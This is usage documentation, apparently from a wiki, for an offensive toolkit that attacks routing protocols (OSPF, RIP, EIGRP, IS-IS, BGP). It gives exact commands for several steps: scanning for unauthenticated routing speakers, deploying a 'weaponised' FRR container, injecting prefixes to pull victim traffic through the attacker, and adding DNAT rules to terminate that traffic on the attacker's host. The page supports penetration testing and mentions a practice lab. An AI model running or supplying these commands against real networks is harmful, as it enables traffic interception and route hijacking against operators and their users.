# DRP usage

Dynamic Routing Protocol attacks cover **OSPFv2, RIPv2, EIGRP, IS-IS and BGP**.
The workflow is the same for all of them:

1. [Scan](#scan) — find vulnerable speakers and build config templates.
2. [Attack](#attack) — deploy a weaponised router and establish an adjacency.
3. [Inject](#inject) — advertise networks to pull traffic toward you.
4. [Redirect](#redirect) — inject **and** terminate the traffic on your host.
5. [Local](#local) — manipulate only ingress traffic to your local subnet.

All commands run as root from `routopsy-toolkit/`. Remember `--clean` when done.

## Scan

The scan phase identifies vulnerable configurations and builds FRR config
templates (in `/tmp/config`, or `--path`) for use in the attack phase. It does
**not** build containers or attack.

```bash
# scan every protocol on eth0
sudo .venv/bin/python main.py --interface eth0 --scan

# scan only OSPF and IS-IS
sudo .venv/bin/python main.py --interface eth0 --protocol ospf isis --scan
```

`--count` sets how many packets to capture. For the multicast IGPs (OSPF/RIP/
EIGRP/IS-IS) a small count works because they chatter continuously. **BGP is
different** — a BGP OPEN only crosses the wire when a session (re)establishes,
so use `--scan-timeout` instead of a fixed count:

```bash
# bounded 20s capture — the right way to scan quiet unicast BGP
sudo .venv/bin/python main.py --interface eth0 --protocol bgp --scan --scan-timeout 20
```

Example detections:

```
[+]Detected a vulnerable OSPF configuration for 10.10.10.1
[+]Detected a vulnerable RIP configuration for 10.40.40.1
[+]Detected a vulnerable EIGRP configuration for 10.50.50.1
[+]Detected a vulnerable IS-IS configuration for 10.60.60.1 (system-id 1921.6800.0001, L2, area 49.0001)
[+]Detected an unauthenticated BGP speaker 10.20.20.1 (AS 65000, router-id 10.20.20.1)
```

A generated template (e.g. `/tmp/config/10.10.10.1_ospfd.conf`) contains exactly
what's needed to join the identified process — inspect or tweak it before
attacking.

## Attack

`--attack` implies `--scan`, then mounts the templates into an
[FRRouting](https://frrouting.org/) container (`routopsy-frr`) running on the
Docker **host network**, so routes it learns are installed into the host's own
routing table.

```bash
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --attack --target 10.10.10.1
```

Inspect the weaponised router at any time:

```bash
sudo docker exec -it routopsy-frr vtysh -c "show ip route"
```

Learned routes also appear on the attacker host (`ip route`), because the
container uses host networking. From here you can enumerate and pivot into the
newly-learned networks. Run `--clean` when finished.

## Inject

`--inject` implies `--attack`. It advertises a network into the routing domain
by creating a static (blackhole) route, redistributing it into the protocol, and
using policy-based routing to forward matched traffic toward the host's default
gateway — a person-in-the-middle for that prefix.

```bash
# OSPF
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --inject 10.99.0.0/16 --target 10.10.10.1
# BGP (pair with --scan-timeout so detection fires)
sudo .venv/bin/python main.py --interface eth0 --protocol bgp --inject 203.0.113.0/24 --target 10.20.20.1 --scan-timeout 20
# IS-IS
sudo .venv/bin/python main.py --interface eth0 --protocol isis --inject 10.88.88.0/24 --target 10.60.60.1
```

Confirm on the victim that the prefix was installed via the attacker, e.g.:

```
O>* 10.99.0.0/16 [110/0] via 10.10.10.254, eth1      # OSPF
I>* 10.88.88.0/24 [115/10] via 10.60.60.254, eth1    # IS-IS
*>i 203.0.113.0/24  10.20.20.254                     # BGP
```

### Protocol notes

- **BGP** peers must accept you. Routopsy defaults the weaponised router's ASN to
  the victim's observed ASN (the internal-BGP case: a compromised iBGP peer or
  route-reflector client), and sets `next-hop-self` so the injected prefix
  advertises correctly. For an eBGP target, edit `router bgp` in the generated
  `<target>_bgpd.conf` to the ASN the victim expects. The victim must be willing
  to peer with you (an explicit neighbour, or a permissive `bgp listen range`).
- **IS-IS** rides 802.3/LLC and has no IP header; Routopsy fingerprints speakers
  from their L1/L2 LAN hellos and reads the target IP from the Interface-Address
  TLV. IS-IS SPF convergence after an adjacency can take ~30s before the injected
  route appears on the victim.

## Redirect

`--redirect` is `--inject` plus an `iptables` DNAT rule, so the matched traffic
terminates on your host instead of being forwarded to the real gateway — useful
for honeypots or for forwarding elsewhere with `socat`.

```bash
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --redirect 1.3.3.0/24 --target 10.10.10.1
```

## Local

`--inject-local` / `--redirect-local` manipulate how traffic *enters* the
attacker's local subnet, without touching flows that originate there. Useful when
classic PitM (e.g. ARP spoofing) is mitigated but you can still steer a victim's
return/ingress traffic.

Two containers are built: an **inner** one that advertises the attacked network
into the protocol, and an **outer** one that forwards it into the wider network
but uses a route-map to avoid installing the route itself — so return traffic
reaches the outer container and is forwarded on to the legitimate host.

```bash
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --inject-local 192.168.76.212/32 --target 10.10.10.1
```

As with redirect, the `-local` redirect variant adds a DNAT rule.

---

Practise all of this safely in the [Playground](Playground). When finished:

```bash
sudo .venv/bin/python main.py --interface eth0 --clean
```
